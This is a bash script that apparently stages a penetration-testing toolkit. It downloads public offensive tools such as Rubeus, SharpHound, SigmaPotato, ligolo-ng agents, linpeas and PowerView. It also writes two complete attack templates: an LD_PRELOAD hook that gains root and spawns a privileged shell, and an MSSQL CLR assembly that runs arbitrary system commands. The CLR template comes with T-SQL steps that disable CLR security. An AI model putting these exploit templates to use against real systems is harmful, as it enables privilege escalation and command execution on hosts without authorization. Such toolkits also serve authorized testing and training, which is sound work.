#!/usr/bin/env bash
# download-windows-tools.sh — populate tools/ with Windows binaries,
# Linux binaries, PowerShell scripts, and code templates.
#
# Strategy: for each artifact, look on disk first (Kali ships a lot of these).
# Only download what we can't find locally. Idempotent: re-running won't
# re-download files that are already in tools/.

set -u

REPO_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
TOOLS_DIR="$REPO_ROOT/tools"

mkdir -p \
    "$TOOLS_DIR/windows" \
    "$TOOLS_DIR/linux" \
    "$TOOLS_DIR/powershell" \
    "$TOOLS_DIR/templates"

declare -a RESULTS=()

cyan()   { printf '\033[36m%s\033[0m\n' "$*"; }
green()  { printf '\033[32m%s\033[0m\n' "$*"; }
yellow() { printf '\033[33m%s\033[0m\n' "$*"; }
red()    { printf '\033[31m%s\033[0m\n' "$*"; }

record() {
    # name|status|source
    RESULTS+=("$1|$2|$3")
}

# Skip the artifact if we've already populated it. Returns 0 if already
# present and non-empty (i.e., caller should skip), 1 otherwise.
already_present() {
    local dest="$1"
    if [[ -s "$dest" ]]; then
        green "[skip] $(basename "$dest") already present at $dest"
        record "$(basename "$dest")" "already" "$dest"
        return 0
    fi
    return 1
}

# Try to satisfy $dest by copying from one of $@ candidate paths.
# Returns 0 on copy, 1 if no candidate was usable.
copy_if_local() {
    local dest="$1"; shift
    local cand
    for cand in "$@"; do
        if [[ -s "$cand" ]]; then
            cp "$cand" "$dest"
            green "[local] $(basename "$dest") <- $cand"
            record "$(basename "$dest")" "local" "$cand"
            return 0
        fi
    done
    return 1
}

# wget with sane defaults; on failure leave no partial file behind.
fetch() {
    local url="$1" dest="$2"
    cyan "[fetch] $url"
    if wget --quiet --show-progress --tries=3 --timeout=30 -O "$dest.part" "$url"; then
        mv "$dest.part" "$dest"
        green "[ok]    $(basename "$dest")"
        record "$(basename "$dest")" "downloaded" "$url"
        return 0
    fi
    rm -f "$dest.part"
    red "[FAIL] $url"
    record "$(basename "$dest")" "failed" "$url"
    return 1
}

# --- Windows binaries -----------------------------------------------------

cyan "=== Windows binaries -> $TOOLS_DIR/windows ==="

# SigmaPotato (preferred from upstream releases; copy from local opt/ if found)
DEST="$TOOLS_DIR/windows/SigmaPotato.exe"
if ! already_present "$DEST"; then
    copy_if_local "$DEST" \
        "/home/kali/Desktop/opt/SigmaPotato.exe" \
    || fetch \
        "https://github.com/tylerdotrar/SigmaPotato/releases/latest/download/SigmaPotato.exe" \
        "$DEST"
fi

# Rubeus (Ghostpack pre-compiled)
DEST="$TOOLS_DIR/windows/Rubeus.exe"
if ! already_present "$DEST"; then
    copy_if_local "$DEST" \
        "/home/kali/Desktop/opt/Rubeus.exe" \
        "/usr/share/windows-resources/binaries/Rubeus.exe" \
    || fetch \
        "https://github.com/r3motecontrol/Ghostpack-CompiledBinaries/raw/master/Rubeus.exe" \
        "$DEST"
fi

# Certify (Ghostpack pre-compiled — backup for Certipy)
DEST="$TOOLS_DIR/windows/Certify.exe"
if ! already_present "$DEST"; then
    copy_if_local "$DEST" \
        "/home/kali/Desktop/opt/Certify.exe" \
    || fetch \
        "https://github.com/r3motecontrol/Ghostpack-CompiledBinaries/raw/master/Certify.exe" \
        "$DEST"
fi

# SharpHound (BloodHound-Legacy ingestor — backup for bloodhound-python)
DEST="$TOOLS_DIR/windows/SharpHound.exe"
if ! already_present "$DEST"; then
    copy_if_local "$DEST" \
        "/usr/share/sharphound/SharpHound.exe" \
        "/home/kali/Desktop/opt/SharpHound.exe" \
    || fetch \
        "https://github.com/SpecterOps/BloodHound-Legacy/raw/main/Collectors/SharpHound.exe" \
        "$DEST"
fi

# Ligolo-ng Windows agent — version-agnostic via GitHub API
DEST="$TOOLS_DIR/windows/ligolo-agent.exe"
if ! already_present "$DEST"; then
    cyan "[ligolo] resolving latest release tag"
    LIGOLO_TAG=$(curl -sf "https://api.github.com/repos/nicocha30/ligolo-ng/releases/latest" \
                 | grep -m1 '"tag_name"' | sed -E 's/.*"v?([^"]+)".*/\1/')
    if [[ -z "$LIGOLO_TAG" ]]; then
        red "[FAIL] could not resolve ligolo-ng release tag"
        record "ligolo-agent.exe" "failed" "github api"
    else
        green "[ligolo] tag $LIGOLO_TAG"
        TMPZ="$(mktemp --suffix=.zip)"
        URL="https://github.com/nicocha30/ligolo-ng/releases/download/v${LIGOLO_TAG}/ligolo-ng_agent_${LIGOLO_TAG}_windows_amd64.zip"
        if wget --quiet --show-progress --tries=3 --timeout=30 -O "$TMPZ" "$URL"; then
            unzip -p "$TMPZ" 'agent.exe' > "$DEST" 2>/dev/null \
                || unzip -p "$TMPZ" '*.exe' > "$DEST"
            if [[ -s "$DEST" ]]; then
                green "[ok]    ligolo-agent.exe (extracted)"
                record "ligolo-agent.exe" "downloaded" "$URL"
            else
                red "[FAIL] zip downloaded but extract returned empty file"
                record "ligolo-agent.exe" "failed" "$URL"
                rm -f "$DEST"
            fi
        else
            red "[FAIL] download $URL"
            record "ligolo-agent.exe" "failed" "$URL"
        fi
        rm -f "$TMPZ"
    fi
fi

# --- Linux binaries -------------------------------------------------------

cyan "=== Linux binaries -> $TOOLS_DIR/linux ==="

# linpeas
DEST="$TOOLS_DIR/linux/linpeas.sh"
if ! already_present "$DEST"; then
    copy_if_local "$DEST" \
        "/usr/share/peass/linpeas/linpeas.sh" \
        "/home/kali/Desktop/opt/linpeas.sh" \
    || fetch \
        "https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh" \
        "$DEST"
    [[ -s "$DEST" ]] && chmod +x "$DEST"
fi

# pspy64
DEST="$TOOLS_DIR/linux/pspy64"
if ! already_present "$DEST"; then
    copy_if_local "$DEST" \
        "/home/kali/Desktop/opt/pspy64" \
    || fetch \
        "https://github.com/DominicBreuker/pspy/releases/latest/download/pspy64" \
        "$DEST"
    [[ -s "$DEST" ]] && chmod +x "$DEST"
fi

# Ligolo-ng Linux agent
DEST="$TOOLS_DIR/linux/ligolo-agent-linux"
if ! already_present "$DEST"; then
    if [[ -z "${LIGOLO_TAG:-}" ]]; then
        LIGOLO_TAG=$(curl -sf "https://api.github.com/repos/nicocha30/ligolo-ng/releases/latest" \
                     | grep -m1 '"tag_name"' | sed -E 's/.*"v?([^"]+)".*/\1/')
    fi
    if [[ -z "$LIGOLO_TAG" ]]; then
        red "[FAIL] could not resolve ligolo-ng release tag"
        record "ligolo-agent-linux" "failed" "github api"
    else
        TMPT="$(mktemp --suffix=.tar.gz)"
        URL="https://github.com/nicocha30/ligolo-ng/releases/download/v${LIGOLO_TAG}/ligolo-ng_agent_${LIGOLO_TAG}_linux_amd64.tar.gz"
        if wget --quiet --show-progress --tries=3 --timeout=30 -O "$TMPT" "$URL"; then
            tar -xzf "$TMPT" -C "$(dirname "$DEST")" agent 2>/dev/null \
                && mv "$(dirname "$DEST")/agent" "$DEST"
            if [[ -s "$DEST" ]]; then
                chmod +x "$DEST"
                green "[ok]    ligolo-agent-linux (extracted)"
                record "ligolo-agent-linux" "downloaded" "$URL"
            else
                red "[FAIL] tarball downloaded but extract returned empty file"
                record "ligolo-agent-linux" "failed" "$URL"
                rm -f "$DEST"
            fi
        else
            red "[FAIL] download $URL"
            record "ligolo-agent-linux" "failed" "$URL"
        fi
        rm -f "$TMPT"
    fi
fi

# --- PowerShell scripts ---------------------------------------------------

cyan "=== PowerShell scripts -> $TOOLS_DIR/powershell ==="

# PowerView (Kali ships PowerSploit)
DEST="$TOOLS_DIR/powershell/PowerView.ps1"
if ! already_present "$DEST"; then
    copy_if_local "$DEST" \
        "/usr/share/windows-resources/powersploit/Recon/PowerView.ps1" \
    || fetch \
        "https://github.com/PowerShellMafia/PowerSploit/raw/master/Recon/PowerView.ps1" \
        "$DEST"
fi

# PowerUpSQL (not on Kali by default)
DEST="$TOOLS_DIR/powershell/PowerUpSQL.ps1"
if ! already_present "$DEST"; then
    fetch \
        "https://github.com/NetSPI/PowerUpSQL/raw/master/PowerUpSQL.ps1" \
        "$DEST"
fi

# Powermad (download upstream — Empire copy may be modified/older)
DEST="$TOOLS_DIR/powershell/Powermad.ps1"
if ! already_present "$DEST"; then
    fetch \
        "https://github.com/Kevin-Robertson/Powermad/raw/master/Powermad.ps1" \
        "$DEST"
fi

# --- Templates ------------------------------------------------------------

cyan "=== Templates -> $TOOLS_DIR/templates ==="

LD_TPL="$TOOLS_DIR/templates/ld_preload_hook.c"
if [[ ! -s "$LD_TPL" ]]; then
    cat > "$LD_TPL" <<'EOF'
/*
 * ld_preload_hook.c — Linux LD_PRELOAD privilege-escalation primitive.
 *
 * USE WHEN: a SUID-root binary (or any program running with elevated
 * privileges) preserves LD_PRELOAD — typically because /etc/sudoers has
 * `Defaults env_keep += "LD_PRELOAD"`, or because env filtering is
 * misconfigured on a custom setuid wrapper.
 *
 * MECHANISM:
 *   1. We override geteuid(); the dynamic linker resolves the symbol to
 *      our shared object first.
 *   2. Inside the override, we elevate the real/effective UID to 0
 *      via setuid(0) before returning.
 *   3. When the SUID program subsequently calls geteuid() (most do),
 *      the process is already root.
 *
 * BUILD:
 *   gcc -shared -fPIC -o /tmp/hook.so ld_preload_hook.c -ldl
 *
 * USE (sudo case, env_keep includes LD_PRELOAD):
 *   sudo LD_PRELOAD=/tmp/hook.so <permitted-binary>
 *
 * USE (custom suid wrapper):
 *   LD_PRELOAD=/tmp/hook.so /path/to/suid-binary
 *
 * If the target binary never calls geteuid(), hook a function it does
 * call (open, fopen, getpwuid, etc.) using the same pattern.
 */

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>

void _init(void) {
    unsetenv("LD_PRELOAD");      /* prevent re-hooking child processes */
    setresuid(0, 0, 0);          /* real, effective, saved -> root */
    system("/bin/sh -p");        /* -p preserves the privilege we just won */
}

uid_t geteuid(void) {
    setresuid(0, 0, 0);
    return 0;
}
EOF
    green "[create] ld_preload_hook.c"
    record "ld_preload_hook.c" "created" "template"
else
    green "[skip] ld_preload_hook.c already present"
    record "ld_preload_hook.c" "already" "$LD_TPL"
fi

CLR_TPL="$TOOLS_DIR/templates/clr_assembly.cs"
if [[ ! -s "$CLR_TPL" ]]; then
    cat > "$CLR_TPL" <<'EOF'
/*
 * clr_assembly.cs — MSSQL CLR assembly: command execution via T-SQL.
 *
 * USE WHEN: you have CONTROL on a database (or sysadmin), and want to
 * execute commands on the SQL Server host without xp_cmdshell. Requires
 * `sp_configure 'clr enabled', 1` and TRUSTWORTHY ON (or signed assembly).
 *
 * BUILD (on Windows or Linux with mono):
 *   csc /target:library /out:cmd_exec.dll clr_assembly.cs
 *   # or: mcs -target:library -out:cmd_exec.dll clr_assembly.cs
 *
 * LOAD INTO MSSQL:
 *   USE master;
 *   EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
 *   EXEC sp_configure 'clr enabled', 1; RECONFIGURE;
 *   EXEC sp_configure 'clr strict security', 0; RECONFIGURE;  -- 2017+
 *   ALTER DATABASE master SET TRUSTWORTHY ON;
 *
 *   -- Hex-encode cmd_exec.dll then:
 *   CREATE ASSEMBLY cmd_exec
 *     FROM 0x4D5A...   -- replace with full hex of cmd_exec.dll
 *     WITH PERMISSION_SET = UNSAFE;
 *
 *   CREATE PROCEDURE dbo.cmd_exec @cmd NVARCHAR(4000)
 *     AS EXTERNAL NAME cmd_exec.StoredProcedures.cmd_exec;
 *
 * INVOKE:
 *   EXEC dbo.cmd_exec 'whoami';
 *
 * HEX HELPER (PowerShell):
 *   ('0x' + ((Get-Content cmd_exec.dll -Encoding Byte | %{ '{0:X2}' -f $_ }) -join ''))
 */

using System;
using System.Data;
using System.Diagnostics;
using System.IO;
using Microsoft.SqlServer.Server;
using System.Data.SqlTypes;

public partial class StoredProcedures
{
    [Microsoft.SqlServer.Server.SqlProcedure]
    public static void cmd_exec(SqlString cmd)
    {
        var psi = new ProcessStartInfo("cmd.exe", "/c " + cmd.Value)
        {
            UseShellExecute        = false,
            RedirectStandardOutput = true,
            RedirectStandardError  = true,
            CreateNoWindow         = true
        };

        using (var p = Process.Start(psi))
        {
            string stdout = p.StandardOutput.ReadToEnd();
            string stderr = p.StandardError.ReadToEnd();
            p.WaitForExit();

            var record = new SqlDataRecord(new SqlMetaData("output", SqlDbType.NVarChar, 4000));
            SqlContext.Pipe.SendResultsStart(record);
            record.SetString(0, stdout + (string.IsNullOrEmpty(stderr) ? "" : "\nERR: " + stderr));
            SqlContext.Pipe.SendResultsRow(record);
            SqlContext.Pipe.SendResultsEnd();
        }
    }
}
EOF
    green "[create] clr_assembly.cs"
    record "clr_assembly.cs" "created" "template"
else
    green "[skip] clr_assembly.cs already present"
    record "clr_assembly.cs" "already" "$CLR_TPL"
fi

# --- Summary --------------------------------------------------------------

echo
cyan "=== File sizes ==="
find "$TOOLS_DIR" -type f \( -name '*.exe' -o -name '*.ps1' -o -name '*.sh' -o -name '*.c' -o -name '*.cs' -o -name 'pspy64' -o -name 'ligolo-agent-linux' \) -printf "%10s  %p\n" | sort -k2

echo
cyan "=== Provenance summary ==="
printf "%-28s %-12s %s\n" "FILE" "STATUS" "SOURCE"
printf "%-28s %-12s %s\n" "----------------------------" "------------" "------"
fail_count=0
for entry in "${RESULTS[@]}"; do
    IFS='|' read -r name status source <<<"$entry"
    case "$status" in
        already)    color="$(green already)" ;;
        local)      color="$(green local)" ;;
        downloaded) color="$(cyan downloaded)" ;;
        created)    color="$(cyan created)" ;;
        failed)     color="$(red FAILED)"; fail_count=$((fail_count+1)) ;;
        *)          color="$status" ;;
    esac
    printf "%-28s %-22b %s\n" "$name" "$color" "$source"
done

echo
if [[ $fail_count -gt 0 ]]; then
    red "$fail_count item(s) failed. Re-run after diagnosing."
    exit 1
fi
green "All staging tools present."
